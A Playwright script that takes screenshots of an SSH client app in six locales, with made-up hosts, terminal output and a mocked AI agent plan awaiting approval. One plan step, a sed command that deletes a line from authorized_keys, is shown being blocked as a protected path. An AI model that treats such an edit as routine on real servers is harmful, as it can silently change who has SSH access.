import { readFileSync } from "node:fs";
import { test, expect } from "@playwright/test";
import { mockTauriInvoke, emitTauriEvent, tracesLast } from "./helpers";

/**
 * Съёмка скриншотов для витрины. **Не тест**, а инструмент.
 *
 * Исключён из обычного прогона в `playwright.config.ts`: он ничего не
 * проверяет, а перезаписывает картинки. Запуск вручную:
 *
 *   SHOOT=1 SHOT_DIR=/tmp/shots pnpm exec playwright test screenshots.spec.ts
 *   # в WebP: magick x.png -quality 85 x.webp
 *
 * Данные ВЫДУМАННЫЕ намеренно: настоящие адреса и логины на витрине продукта
 * про безопасность — подарок тому, кто будет её изучать.
 */
const SHOT_DIR = process.env.SHOT_DIR ?? "/tmp/darwaza-shots";

/**
 * Снимаем на всех шести языках.
 *
 * Одна картинка на все страницы подрывает ровно тот довод, который мы
 * заявляем: турок на турецкой странице видел бы узбекское меню.
 */
const LOCALES = ["uz", "ru", "en", "kk", "ky", "tr"] as const;

// Порядок действий важен дважды: xterm верстает строки по ТЕКУЩЕЙ ширине
// панели, поэтому вывод подаётся только после разделения экрана и после
// открытия файлового браузера. Иначе текст переносится посреди слова.
/**
 * Замысел плана — на языке страницы.
 *
 * Переводится отдельно от интерфейса: это текст, который на живом экране
 * пишет агент, а он пишет на языке владельца. Английская фраза на турецкой
 * странице подрывала бы ровно тот довод, ради которого снимок и делается.
 */
const AGENT_INTENT: Record<string, string> = {
  uz: "Nginx sozlamasini yangilash va xizmatni qayta yuklash",
  ru: "Обновить настройку nginx и перезагрузить службу",
  en: "Update the nginx configuration and reload the service",
  kk: "Nginx баптауын жаңартып, қызметті қайта жүктеу",
  ky: "Nginx жөндөөсүн жаңылап, кызматты кайра жүктөө",
  tr: "Nginx yapılandırmasını güncelle ve servisi yeniden yükle",
};

const G = "\u001b[32m";
const Y = "\u001b[33m";
const B = "\u001b[1;34m";
const R = "\u001b[0m";

const THEMES = ["dark", "light"] as const;

async function useLocale(page: any, locale: string) {
  await page.addInitScript((l: string) => {
    window.localStorage.setItem("locale", l);
  }, locale);
}

async function connect(page: any, name: string) {
  await page.getByTestId("host-row").filter({ hasText: name })
    .getByTestId("host-connect").click();
}

function host(id: number, name: string, hostname: string, group: number | null = 1) {
  return {
    id, groupId: group, name, hostname, port: 22, username: "deploy",
    identityId: null, authMethod: "publickey", color: null, icon: null,
    jumpHostId: null, forwardAgent: false, keepAliveInterval: 30,
    description: null, lastConnectedAt: null,
    createdAt: "2026-10-01T00:00:00Z", updatedAt: "2026-10-01T00:00:00Z",
  };
}

// Адреса — из документационных диапазонов (RFC 5737), имена — example.com.
const HOSTS = [
  host(1, "prod-01", "203.0.113.10"),
  host(2, "prod-02", "203.0.113.11"),
  host(3, "staging-01", "198.51.100.20", 2),
  host(4, "db-01", "203.0.113.30"),
];

function handlers(theme: string, extra: Record<string, unknown> = {}) {
  let n = 0;
  return {
    hosts_list: () => HOSTS,
    groups_list: () => [
      { id: 1, name: "Production", parentId: null, sortOrder: 0,
        createdAt: "2026-10-01T00:00:00Z", updatedAt: "2026-10-01T00:00:00Z" },
      { id: 2, name: "Staging", parentId: null, sortOrder: 1,
        createdAt: "2026-10-01T00:00:00Z", updatedAt: "2026-10-01T00:00:00Z" },
    ],
    snippets_list: () => [],
    settings_all: () => ({ "terminal.font.size": "14", "app.theme": theme }),
    settings_get: (a: any) =>
      a?.key === "app.theme" ? theme : a?.key === "terminal.font.size" ? "14" : null,
    ssh_active_sessions: () => [],
    ssh_connect: () => ({ sessionId: `shot-${++n}` }),
    ssh_disconnect: () => {}, ssh_send: () => {}, ssh_resize: () => {},
    // Без ответа на замер вкладка через секунды пишет «Связь нестабильна…».
    ssh_latency: () => 12,
    master_status: () => ({ enabled: false, unlocked: false, lockoutSecondsLeft: 0, failedAttempts: 0, totpEnabled: false, minLength: 12 }),
    recordings_list: () => [], recordings_dir: () => "/rec", recordings_total_size: () => 0,
    agent_plans_pending: () => [],
    agent_plan_approve: () => true, agent_plan_reject: () => true,
    ...extra,
  };
}

async function feed(page: any, sessionId: string, lines: string[]) {
  for (const line of lines) {
    await emitTauriEvent(page, "session:data", {
      event: "data", sessionId,
      chunk: Array.from(new TextEncoder().encode(line)),
    });
  }
}

const prompt = (h: string) => G + "deploy@" + h + R + ":~$ ";

async function connectAll(page: any, names: string[]) {
  for (const name of names) {
    await page.getByTestId("library-tab").click();
    await connect(page, name);
  }
  for (let i = 1; i <= names.length; i++) {
    await emitTauriEvent(page, "session:status", { event: "status", sessionId: `shot-${i}`, status: "CONNECTED" });
  }
}

/** Три панели: 50% слева, справа 25/25 — бросками вкладок, как это делает человек. */

async function settle(page: any) {
  await page.evaluate(() => (document.activeElement as HTMLElement | null)?.blur?.());
  await page.mouse.move(1590, 990);
  await page.waitForTimeout(500);
}

async function shoot(page: any, theme: string, name: string, locale: string) {
  const file = `${SHOT_DIR}/${locale}/${name}${theme === "light" ? "-light" : ""}.png`;
  await page.screenshot({ path: file });
}

for (const locale of LOCALES) {
  for (const theme of THEMES) {
    test(`terminal-${locale}-${theme}`, async ({ page }) => {
      await useLocale(page, locale);
      await page.setViewportSize({ width: 1600, height: 1000 });
      await mockTauriInvoke(page, handlers(theme));
      await page.goto("/hosts");
      await connectAll(page, ["prod-01", "prod-02", "staging-01"]);

      // Левая панель — prod-01; prod-02 бросаем на её правый край, затем
      // staging-01 — на нижний край prod-02. Получается 50 + 25/25.
      const tabs = page.getByTestId("session-tab");
      await tabs.nth(0).click(); // видна только активная панель — делаем ею prod-01
      await tabs.nth(1).dragTo(page.locator('[data-session-id="shot-1"]'), {
        targetPosition: { x: 1200, y: 300 },
      });
      await page.waitForTimeout(300);
      await tabs.nth(2).dragTo(page.locator('[data-session-id="shot-2"]'), {
        targetPosition: { x: 300, y: 900 },
      });
      await page.waitForTimeout(500);

      await feed(page, "shot-1", [
        prompt("prod-01") + "docker ps\r\n",
        "CONTAINER ID  IMAGE              STATUS         PORTS                  NAMES\r\n",
        "3f1c9a7b2e10  example/web:2.4.1  Up 3 days      0.0.0.0:8080->8080/tcp web\r\n",
        "a82d41c0e5f7  example/worker:2.4 Up 3 days                             worker\r\n",
        "5be0172c9d34  redis:7-alpine     Up 12 days     6379/tcp               cache\r\n",
        "c71a8e03fb62  postgres:16        Up 12 days     5432/tcp               db\r\n",
        prompt("prod-01") + "uptime\r\n",
        " 14:22:05 up 42 days,  3:11,  2 users,  load average: 0.14, 0.09, 0.08\r\n",
        prompt("prod-01") + "df -h /srv\r\n",
        "Filesystem      Size  Used Avail Use% Mounted on\r\n",
        "/dev/nvme0n1p2   64G   28G   33G  46% /srv\r\n",
        prompt("prod-01") + "ls /srv/app\r\n",
        B + "current" + R + "  " + B + "releases" + R + "  " + B + "shared" + R + "  config.yml\r\n",
        prompt("prod-01"),
      ]);
      await feed(page, "shot-2", [
        prompt("prod-02") + "systemctl status nginx --no-pager\r\n",
        G + "●" + R + " nginx.service - A high performance web server\r\n",
        "     Loaded: loaded (/lib/systemd/system/nginx.service; enabled)\r\n",
        "     Active: " + G + "active (running)" + R + " since Mon 2026-10-26 09:14:02\r\n",
        "   Main PID: 1284 (nginx)\r\n",
        "      Tasks: 5 (limit: 18760)\r\n",
        "     Memory: 12.4M\r\n",
        prompt("prod-02") + "nginx -t\r\n",
        "nginx: configuration file /etc/nginx/nginx.conf test is successful\r\n",
        prompt("prod-02"),
      ]);
      await feed(page, "shot-3", [
        prompt("staging-01") + "tail -n 6 /var/log/app.log\r\n",
        "12:41:02 INFO  worker started\r\n",
        "12:41:07 INFO  cache warmed in 4.2s\r\n",
        "12:44:13 INFO  GET /health 200 3ms\r\n",
        "12:44:41 " + Y + "WARN" + R + "  slow query 412ms\r\n",
        "12:45:02 INFO  GET /api/items 200 18ms\r\n",
        "12:45:09 INFO  deploy 2.4.1 finished\r\n",
        prompt("staging-01"),
      ]);
      await settle(page);
      await shoot(page, theme, "terminal", locale);
    });

    test(`agent-${locale}-${theme}`, async ({ page }) => {
      await useLocale(page, locale);
      await page.setViewportSize({ width: 1600, height: 1000 });
      await mockTauriInvoke(page, handlers(theme));
      await page.goto("/hosts");
      await connectAll(page, ["prod-01", "prod-02"]);
      const tabs = page.getByTestId("session-tab");
      await tabs.nth(0).click(); // видна только активная панель — делаем ею prod-01
      await tabs.nth(1).dragTo(page.locator('[data-session-id="shot-1"]'), {
        targetPosition: { x: 1200, y: 300 },
      });
      await page.waitForTimeout(400);
      await feed(page, "shot-1", [
        prompt("prod-01") + "systemctl status nginx --no-pager\r\n",
        G + "●" + R + " nginx.service - A high performance web server\r\n",
        "     Active: " + G + "active (running)" + R + " since Mon 2026-10-26 09:14:02\r\n",
        prompt("prod-01") + "nginx -T | grep -c server_name\r\n",
        "7\r\n",
        prompt("prod-01") + "ls /etc/nginx/conf.d/\r\n",
        "example.conf  upstream.conf\r\n",
        prompt("prod-01"),
      ]);
      await feed(page, "shot-2", [
        prompt("prod-02") + "curl -sI localhost | head -3\r\n",
        "HTTP/1.1 200 OK\r\n",
        "Server: nginx/1.26.2\r\n",
        prompt("prod-02"),
      ]);
      await emitTauriEvent(page, "agent://plan", {
        id: "shot-plan",
        host: "prod-01",
        hostId: 1,
        hostAddress: "203.0.113.10",
        hostUser: "deploy",
        client: "claude-mcp",
        session: "1a2b-3c4d",
        expiresAt: Date.now() + 284_000,
        intent: AGENT_INTENT[locale],
        steps: [
          { kind: "check", title: "nginx -t" },
          {
            kind: "edit",
            title: "/etc/nginx/conf.d/example.conf",
            diff: [
              { kind: "context", text: "server {" },
              { kind: "context", text: "    server_name example.com;" },
              { kind: "removed", text: "    listen 80;" },
              { kind: "added", text: "    listen 443 ssl;" },
              { kind: "added", text: "    ssl_certificate /etc/letsencrypt/live/example.com/fullchain.pem;" },
              { kind: "context", text: "}" },
            ],
          },
          {
            kind: "edit",
            title: "/etc/nginx/conf.d/upstream.conf",
            diff: [
              { kind: "removed", text: "    server 127.0.0.1:8080;" },
              { kind: "added", text: "    server 127.0.0.1:8081;" },
            ],
          },
          { kind: "service", title: "systemctl reload nginx" },
          {
            kind: "blocked",
            title: "sed -i '/deploy-old/d' /home/deploy/.ssh/authorized_keys",
            blockedReason: "изменение 'authorized_keys' через агента не выполняется",
            blockedCode: "protected_path",
            blockedArg: "authorized_keys",
          },
          { kind: "skipped", title: "systemctl restart ssh" },
        ],
      });
      await settle(page);
      await shoot(page, theme, "agent", locale);
    });
  }

  test(`sftp-${locale}`, async ({ page }) => {
    await useLocale(page, locale);
    await page.setViewportSize({ width: 1600, height: 1000 });
    await mockTauriInvoke(page, handlers("dark", {
      local_home: () => "/home/deploy",
      local_parent: () => "/home",
      local_list: () => [
        { name: "releases", path: "/home/deploy/releases", kind: "dir", size: 0 },
        { name: "app-2.4.1.tar.gz", path: "/home/deploy/app-2.4.1.tar.gz", kind: "file", size: 48210944 },
        { name: "nginx.conf", path: "/home/deploy/nginx.conf", kind: "file", size: 3120 },
        { name: "deploy.sh", path: "/home/deploy/deploy.sh", kind: "file", size: 1840 },
      ],
      sftp_home: () => "/srv/app",
      sftp_list: () => [
        { name: "current", path: "/srv/app/current", kind: "dir", size: 0 },
        { name: "releases", path: "/srv/app/releases", kind: "dir", size: 0 },
        { name: "shared", path: "/srv/app/shared", kind: "dir", size: 0 },
        { name: "app-2.4.0.tar.gz", path: "/srv/app/app-2.4.0.tar.gz", kind: "file", size: 47992832 },
        { name: "config.yml", path: "/srv/app/config.yml", kind: "file", size: 2048 },
      ],
      transfers_download_dir: () => "/home/deploy/Downloads",
    }));
    await page.goto("/hosts");
    await connect(page, "prod-01");
    await emitTauriEvent(page, "session:status", { event: "status", sessionId: "shot-1", status: "CONNECTED" });
    await page.getByTestId("sftp-toggle").click();
    await expect(page.getByTestId("remote-entry").first()).toBeVisible();
    await feed(page, "shot-1", [
      prompt("prod-01") + "ls /srv/app\r\n",
      "current  releases  shared\r\n",
      prompt("prod-01") + "df -h /srv\r\n",
      "Size  Used Avail Use%\r\n",
      " 64G   28G   33G  46%\r\n",
      prompt("prod-01"),
    ]);
    await emitTauriEvent(page, "transfer:progress", {
      id: "t-1", kind: "upload", name: "app-2.4.1.tar.gz",
      transferred: 31457280, total: 48210944, status: "RUNNING",
    });
    await emitTauriEvent(page, "transfer:progress", {
      id: "t-2", kind: "download", name: "config.yml",
      transferred: 2048, total: 2048, status: "DONE",
    });
    await settle(page);
    await shoot(page, "dark", "sftp", locale);
  });

  test(`hostkey-${locale}`, async ({ page }) => {
    await useLocale(page, locale);
    await page.setViewportSize({ width: 1600, height: 1000 });
    await mockTauriInvoke(page, handlers("dark"));
    await page.goto("/hosts");
    await connect(page, "prod-01");
    await emitTauriEvent(page, "session:host_key_prompt", {
      sessionId: "shot-1",
      promptId: "shot-key-1",
      hostname: "203.0.113.10:22",
      keyType: "ssh-ed25519",
      fingerprint: "SHA256:9Yk3xQvT2mR8pL4nW7sD1cF6hJ0bV5gA3eZ8uK2yX4M",
      kind: "changed",
      previousFingerprint: "SHA256:4Bn7mK1qW9zR3tY6uP0sX2vC8dG5hL7jN4aE1fT9wQ6",
    });
    await settle(page);
    await shoot(page, "dark", "hostkey", locale);
  });
}

/**
 * Снимки не для витрины, а на просмотр: итоги планов агента в углу окна.
 * Файлы `review-plan-result-*` в папке русской локали, обе темы.
 */
for (const theme of THEMES) {
  test(`review-plan-result-${theme}`, async ({ page }) => {
    await useLocale(page, "ru");
    await page.setViewportSize({ width: 1600, height: 1000 });
    await mockTauriInvoke(page, handlers(theme));
    await page.goto("/hosts");

    const okSteps = ["nginx -t", "systemctl reload nginx", "systemctl is-active nginx"];
    const ok = (planId: string, hostName: string) => ({
      planId, host: hostName, status: "completed", reason: null, done: okSteps.length, total: okSteps.length, unattended: false,
      steps: okSteps.map((title) => ({ title, outcome: "done", exitCode: 0 })),
    });
    const bad = (planId: string, hostName: string) => ({
      planId, host: hostName, status: "stopped", done: 1, total: 3, unattended: false,
      reason: "nginx: [emerg] unknown directive \"proxy_passs\" in /etc/nginx/sites-enabled/app.conf:14",
      steps: [
        { title: "nginx -t", outcome: "done", exitCode: 0 },
        { title: "systemctl reload nginx", outcome: "failed", exitCode: 1 },
        { title: "systemctl is-active nginx", outcome: "notRun", exitCode: null },
      ],
    });
    // Строка об успехе держится 4 с после последнего успеха — снимок делается раньше.

    // 1. Один успех.
    await emitTauriEvent(page, "agent://plan_result", ok("r1", "prod-01"));
    await settle(page);
    await shoot(page, theme, "review-plan-result-1-success", "ru");

    // 2. Успехи подряд — счётчик.
    await emitTauriEvent(page, "agent://plan_result", ok("r2", "prod-02"));
    await emitTauriEvent(page, "agent://plan_result", ok("r3", "staging-01"));
    await settle(page);
    await shoot(page, theme, "review-plan-result-2-success-counter", "ru");

    // 3. Успех с раскрытыми шагами.
    await page.getByTestId("plan-result-done-details").click();
    await settle(page);
    await shoot(page, theme, "review-plan-result-3-success-details", "ru");
    await page.getByTestId("plan-result-done-close").click();

    // 4. Остановка, свёрнута; ждут ещё две.
    await emitTauriEvent(page, "agent://plan_result", bad("r4", "prod-01"));
    await emitTauriEvent(page, "agent://plan_result", bad("r5", "prod-02"));
    await emitTauriEvent(page, "agent://plan_result", bad("r6", "staging-01"));
    await expect(page.getByTestId("plan-result-dialog")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-plan-result-4-stopped", "ru");

    // 5. Остановка с раскрытыми шагами.
    await page.getByTestId("plan-result-details").click();
    await settle(page);
    await shoot(page, theme, "review-plan-result-5-stopped-details", "ru");

    // 6. Остановка и успех одновременно.
    await emitTauriEvent(page, "agent://plan_result", ok("r7", "prod-02"));
    await settle(page);
    await shoot(page, theme, "review-plan-result-6-both", "ru");

    // 7. Счётчик планов, прошедших без вопроса: рядом с остановкой.
    await emitTauriEvent(page, "agent://unattended_changed", {
      count: 12, since: new Date(Date.now() - 3 * 3600_000).toISOString(), hosts: ["prod-01", "prod-02", "staging-01"], afterId: 0,
    });
    await settle(page);
    await shoot(page, theme, "review-plan-result-7-unattended", "ru");
  });
}

/**
 * Снимки на просмотр: записи сеансов — пустой список, список, проигрыватель,
 * настройка. Файлы `review-recordings-*` в папке русской локали, обе темы.
 */
for (const theme of THEMES) {
  test(`review-recordings-${theme}`, async ({ page }) => {
    await useLocale(page, "ru");
    await page.setViewportSize({ width: 1600, height: 1000 });
    let files: any[] = [];
    const cast = [
      JSON.stringify({ version: 2, width: 100, height: 28, timestamp: 1766480000, title: "prod-01 (203.0.113.10)" }),
      JSON.stringify([0.2, "o", prompt("prod-01") + "systemctl status nginx\r\n"]),
      JSON.stringify([0.9, "o", "● nginx.service - A high performance web server\r\n     Active: active (running) since Tue 2026-12-22 08:14:02 UTC\r\n"]),
      JSON.stringify([4, "o", prompt("prod-01") + "df -h /\r\n/dev/vda1   80G   31G   46G  41% /\r\n"]),
      JSON.stringify([95, "o", prompt("prod-01")]),
    ];
    await mockTauriInvoke(page, handlers(theme, {
      recordings_list: () => files,
      recordings_total_size: () => files.reduce((sum, f) => sum + f.size, 0),
      recordings_active: () => [],
      recording_read: () => ({ lines: cast, nextOffset: 1, eof: true }),
    }));

    // 1. Пустой список: как включить запись.
    await page.goto("/recordings");
    await expect(page.getByTestId("recordings-open-settings")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-recordings-1-empty", "ru");

    // 2. Настройка «Записывать все сеансы».
    await page.getByTestId("recordings-open-settings").click();
    await expect(page.getByTestId("record-all")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-recordings-2-setting", "ru");

    // 2б. Окно с последствиями перед включением.
    await page.getByTestId("record-all").click();
    await expect(page.getByRole("alertdialog")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-recordings-2b-confirm", "ru");
    await page.keyboard.press("Escape");
    await expect(page.getByRole("alertdialog")).toHaveCount(0);

    // 3. Список: готовая запись и идущая.
    files = [
      { name: "prod-01-20261222-081500.cast", path: "/rec/prod-01-20261222-081500.cast", size: 48211, modified: 1766480095, title: "prod-01 (203.0.113.10)", startedAt: 1766480000, durationSeconds: 95, active: false },
      { name: "staging-01-20261223-101200.cast", path: "/rec/staging-01-20261223-101200.cast", size: 9120, modified: 1766570000, title: "staging-01 (198.51.100.20)", startedAt: 1766569900, durationSeconds: 100, active: true },
    ];
    await page.goto("/recordings");
    await expect(page.getByTestId("recording-row")).toHaveCount(2);
    await settle(page);
    await shoot(page, theme, "review-recordings-3-list", "ru");

    // 4. Проигрыватель на паузе, с найденным текстом.
    await page.getByTestId("recording-row").first().click();
    await expect(page.getByTestId("player-screen")).toContainText("systemctl");
    await page.getByTestId("player-toggle").click();
    await page.getByTestId("player-search").fill("41%");
    await page.getByTestId("player-search").press("Enter");
    await expect(page.getByTestId("player-screen")).toContainText("41%");
    await settle(page);
    await shoot(page, theme, "review-recordings-4-player", "ru");
  });
}

/**
 * Снимки на просмотр: список серверов с сортировкой и столбцом «Последнее
 * подключение». Файлы `review-hosts-*` в папке русской локали, обе темы.
 */
for (const theme of THEMES) {
  test(`review-hosts-${theme}`, async ({ page }) => {
    await useLocale(page, "ru");
    await page.setViewportSize({ width: 1600, height: 1000 });
    const ago = (minutes: number) => new Date(Date.now() - minutes * 60_000 - 5000).toISOString();
    const list = [
      { ...host(1, "prod-01", "203.0.113.10"), lastConnectedAt: ago(5) },
      { ...host(2, "prod-02", "203.0.113.11"), lastConnectedAt: ago(3 * 60) },
      { ...host(3, "staging-01", "198.51.100.20", 2), lastConnectedAt: ago(6 * 24 * 60) },
      { ...host(4, "db-01", "203.0.113.30"), lastConnectedAt: ago(200 * 24 * 60) },
      host(5, "backup-01", "203.0.113.40", null),
      host(6, "archive-01", "203.0.113.41", null),
    ];
    await mockTauriInvoke(page, handlers(theme, { hosts_list: () => list }));

    // 1. По умолчанию: свежие сверху, «никогда» — внизу по имени.
    await page.goto("/hosts");
    await expect(page.getByTestId("host-row")).toHaveCount(6);
    await settle(page);
    await shoot(page, theme, "review-hosts-1-default", "ru");

    // 2. По имени.
    await page.getByTestId("hosts-sort-name").click();
    await settle(page);
    await shoot(page, theme, "review-hosts-2-by-name", "ru");

    // 3. По группе: без группы — внизу.
    await page.getByTestId("hosts-sort-group").click();
    await settle(page);
    await shoot(page, theme, "review-hosts-3-by-group", "ru");
  });
}

/**
 * Снимки на просмотр: «Ключи» — метка «Не используется», кнопка удаления
 * неиспользуемых паролей, окно подтверждения, итог. Файлы `review-keys-*`.
 */
for (const theme of THEMES) {
  test(`review-keys-${theme}`, async ({ page }) => {
    await useLocale(page, "ru");
    await page.setViewportSize({ width: 1600, height: 1000 });
    const item = (id: number, label: string, extra: Record<string, unknown> = {}) => ({
      id, label, kind: "password", keyPath: null, keyringRef: `ref-${id}`, hasPassphrase: false, hasTotp: false,
      publicKey: null, createdAt: "2026-10-01T00:00:00Z", updatedAt: "2026-10-01T00:00:00Z",
      usedBy: 0, madeByHostForm: true, unused: true, cleanable: true, ...extra,
    });
    let list: any[] = [
      item(1, "deploy@prod", { kind: "private_key", keyPath: "~/.ssh/id_ed25519", usedBy: 3, madeByHostForm: false, unused: false, cleanable: false }),
      item(2, "prod-01 (пароль)", { usedBy: 1, unused: false, cleanable: false }),
      // Как у владельца: одинаковые названия, различает их только дата создания.
      ...Array.from({ length: 8 }, (_, i) => item(10 + i, "deploy@203.0.113.10", { createdAt: `2026-1${i % 3}-0${i + 1}T1${i}:05:00Z` })),
      item(30, "старый пароль бэкапа", { madeByHostForm: false, cleanable: false }),
    ];
    await mockTauriInvoke(page, handlers(theme, {
      identities_list: () => list,
      identities_remove_unused_passwords: (a: any) => {
        list = list.filter((x) => !a.ids.includes(x.id) || x.id === 17);
        return { removed: a.ids.filter((id: number) => id !== 17), skipped: [{ id: 17, reason: "inUse" }], secretsLeft: [], error: null };
      },
    }));

    await page.goto("/identities");
    await expect(page.getByTestId("identities-cleanup")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-keys-1-list", "ru");

    await page.getByTestId("identities-cleanup").click();
    await expect(page.getByRole("alertdialog")).toBeVisible();
    await page.waitForTimeout(400);
    await shoot(page, theme, "review-keys-2-confirm", "ru");

    await page.getByRole("alertdialog").getByRole("button", { name: /^Удалить \(/ }).click();
    await expect(page.getByTestId("identities-cleanup-result")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-keys-3-result", "ru");
  });
}

/**
 * Снимки на просмотр: аватары хостов — знаки ОС, буквы, сгенерированные
 * картинки; выбор в форме. Файлы `review-avatars-*`, русская локаль, обе темы.
 */
for (const theme of THEMES) {
  test(`review-avatars-${theme}`, async ({ page }) => {
    await useLocale(page, "ru");
    await page.setViewportSize({ width: 1600, height: 1000 });
    // Все знаки ОС, которые умеет ядро, затем буквы и сгенерированные.
    const systems = [
      "ubuntu", "debian", "centos", "rhel", "rocky", "almalinux", "fedora", "alpine",
      "arch", "opensuse", "amzn", "freebsd", "openbsd", "netbsd", "macos", "windows",
    ];
    const list: any[] = systems.map((osId, i) => ({
      ...host(i + 1, `${osId}-01`, `203.0.113.${10 + i}`), osId, avatar: null,
    }));
    list.push({ ...host(40, "backup", "203.0.113.90", null), osId: null, avatar: null });
    list.push({ ...host(41, "ярус-2", "203.0.113.91", null), osId: null, avatar: null });
    ["k3n9x2ab", "p0q7r5st", "m4v8w1yz", "a1b2c3d4"].forEach((seed, i) => {
      list.push({ ...host(50 + i, `app-0${i + 1}`, `198.51.100.${30 + i}`, 2), osId: "ubuntu", avatar: `gen:${seed}` });
    });
    await mockTauriInvoke(page, handlers(theme, {
      hosts_list: () => list, identities_list: () => [],
      hosts_update: (a: any) => ({ ...list[0], ...a.data }),
    }));

    // 1–2. Список по имени: все знаки ОС, буквы, сгенерированные (две страницы прокрутки).
    await page.goto("/hosts");
    await page.getByTestId("hosts-sort-name").click();
    await expect(page.getByTestId("host-row")).toHaveCount(list.length);
    await settle(page);
    await shoot(page, theme, "review-avatars-1-list", "ru");
    await page.getByTestId("host-row").last().scrollIntoViewIfNeeded();
    await settle(page);
    await shoot(page, theme, "review-avatars-2-list-end", "ru");

    // Сетка всех знаков ОС во всех размерах, в которых они бывают: вкладка,
    // палитра, форма, список. Плитки — копии настоящих из строк списка.
    await page.evaluate(() => {
      const grid = document.createElement("div");
      grid.id = "avatar-grid";
      grid.className = "bg-surface text-on-surface";
      grid.style.cssText =
        "position:fixed;inset:0;z-index:999;display:grid;grid-template-columns:repeat(4,1fr);gap:40px 24px;padding:48px;align-content:start";
      for (const tile of document.querySelectorAll<HTMLElement>('[data-testid="host-row"] [data-kind="os"]')) {
        const item = document.createElement("div");
        item.style.cssText = "display:flex;align-items:center;gap:12px";
        for (const size of [16, 20, 24, 32, 36]) {
          const copy = tile.cloneNode(true) as HTMLElement;
          copy.style.width = copy.style.height = `${size}px`;
          copy.style.borderRadius = `${Math.round(size * 0.22)}px`;
          item.append(copy);
        }
        item.append(tile.closest("tr")?.querySelector("td")?.textContent?.trim().split(/\s/)[0] ?? "");
        grid.append(item);
      }
      document.body.append(grid);
    });
    await shoot(page, theme, "review-avatars-0-grid", "ru");
    await page.evaluate(() => document.getElementById("avatar-grid")?.remove());

    // 3. Палитра команд.
    await page.keyboard.press("Control+k");
    await expect(page.getByRole("dialog")).toBeVisible();
    await page.waitForTimeout(300);
    await shoot(page, theme, "review-avatars-3-palette", "ru");
    await page.keyboard.press("Escape");

    // 4–5. Выбор в форме: «Авто» и выбранная аватарка.
    await page.goto("/hosts/1/edit");
    await page.getByTestId("avatar-picker").scrollIntoViewIfNeeded();
    await settle(page);
    await shoot(page, theme, "review-avatars-4-form-auto", "ru");
    await page.getByTestId("avatar-option").nth(4).click();
    await settle(page);
    await shoot(page, theme, "review-avatars-5-form-chosen", "ru");

    // 6. Вкладки сеансов.
    await page.goto("/hosts");
    await connectAll(page, ["ubuntu-01", "debian-01", "backup", "app-01"]);
    await settle(page);
    await shoot(page, theme, "review-avatars-6-tabs", "ru");
  });
}

/**
 * Снимки на просмотр: разделы настроек в трёх локалях (в uz и kk строки
 * длиннее) — слипшиеся поля и обрезанные подсказки видны здесь.
 * Файлы `review-settings-*` в папке своей локали, обе темы.
 */
for (const locale of ["ru", "uz", "kk"]) {
  for (const theme of THEMES) {
    test(`review-settings-${locale}-${theme}`, async ({ page }) => {
      await useLocale(page, locale);
      // Окно поуже обычного: обрезанное краем карточки видно раньше.
      await page.setViewportSize({ width: 1100, height: 900 });
      await mockTauriInvoke(page, handlers(theme, { identities_list: () => [], known_hosts_list: () => [] }));
      for (const section of ["appearance", "ssh", "terminal", "security", "reports", "about"]) {
        await page.goto(`/settings?section=${section}`);
        await settle(page);
        await shoot(page, theme, `review-settings-${section}`, locale);
      }
    });
  }
}

/**
 * Снимки на просмотр: история подключений с записями сеансов и блок «Записи»
 * в настройках. Файлы `review-history-*`, русская локаль, обе темы.
 */
for (const theme of THEMES) {
  test(`review-history-${theme}`, async ({ page }) => {
    await useLocale(page, "ru");
    await page.setViewportSize({ width: 1600, height: 1000 });
    const at = (hoursAgo: number) => new Date(Date.now() - hoursAgo * 3600_000).toISOString();
    const row = (id: number, start: number, hours: number | null, extra: Record<string, unknown> = {}) => ({
      id, hostId: 1, sessionId: `s-${id}`, startedAt: at(start), endedAt: hours === null ? null : at(start - hours),
      status: "success", error: null, recordings: [], ...extra,
    });
    const rec = (name: string, extra: Record<string, unknown> = {}) => ({
      name, missing: false, size: 640_000, durationSeconds: 2280, startedAt: 1766480000, active: false, ...extra,
    });
    const cast = [
      JSON.stringify({ version: 2, width: 100, height: 28, timestamp: 1766480000, title: "prod-01 (203.0.113.10)" }),
      JSON.stringify([0.2, "o", prompt("prod-01") + "systemctl status nginx\r\n"]),
      JSON.stringify([0.9, "o", "● nginx.service - A high performance web server\r\n     Active: active (running)\r\n"]),
      JSON.stringify([95, "o", prompt("prod-01")]),
    ];
    await mockTauriInvoke(page, handlers(theme, {
      identities_list: () => [],
      connection_history: () => [
        row(6, 0.5, null, { status: "connected", recordings: [rec("prod-01-now.cast", { active: true, durationSeconds: 1800 })] }),
        row(5, 5, 2, { recordings: [rec("prod-01-a.cast"), rec("prod-01-b.cast", { durationSeconds: 410, size: 96_000 })] }),
        row(4, 26, 0, { status: "failed", error: "Permission denied (publickey)" }),
        row(3, 30, 0.2, { recordings: [rec("prod-01-gone.cast", { missing: true, size: null, durationSeconds: null })] }),
        row(2, 72, 1.2),
      ],
      host_unlinked_recordings: () => [{
        name: "prod-01-20261103-164500.cast", path: "/rec/prod-01-20261103-164500.cast", size: 380_000, modified: 1762188300,
        title: "prod-01 (203.0.113.10)", startedAt: 1762188300, durationSeconds: 1440, active: false,
      }],
      recordings_dir: () => "/home/user/.local/share/darwaza/recordings",
      recordings_total_size: () => 1_480_000_000,
      recording_read: () => ({ lines: cast, nextOffset: 1, eof: true }),
    }));

    // 1. История подключений с записями.
    await page.goto("/hosts");
    await page.getByTestId("host-row").filter({ hasText: "prod-01" }).getByTestId("host-manage").click();
    await page.getByTestId("host-hub-tab-history").click();
    await expect(page.getByTestId("history-row").first()).toBeVisible();
    await page.waitForTimeout(500);
    await shoot(page, theme, "review-history-1-list", "ru");

    // 2. Проигрыватель, открытый из строки истории.
    await page.getByTestId("history-play").nth(1).click();
    await expect(page.getByTestId("player-screen")).toContainText("nginx");
    await page.waitForTimeout(500);
    await shoot(page, theme, "review-history-2-player", "ru");

    // 3. Настройки → SSH: блок «Записи».
    await page.goto("/settings?section=ssh");
    await expect(page.getByTestId("settings-recordings-folder")).toBeVisible();
    await settle(page);
    await shoot(page, theme, "review-history-3-settings", "ru");
  });
}

/**
 * Снимки на просмотр: поиск по имени в подпапках на экране файлов. Файлы
 * `review-sftp-search-*`, русская локаль, обе темы.
 */
for (const theme of THEMES) {
  test(`review-sftp-search-${theme}`, async ({ page }) => {
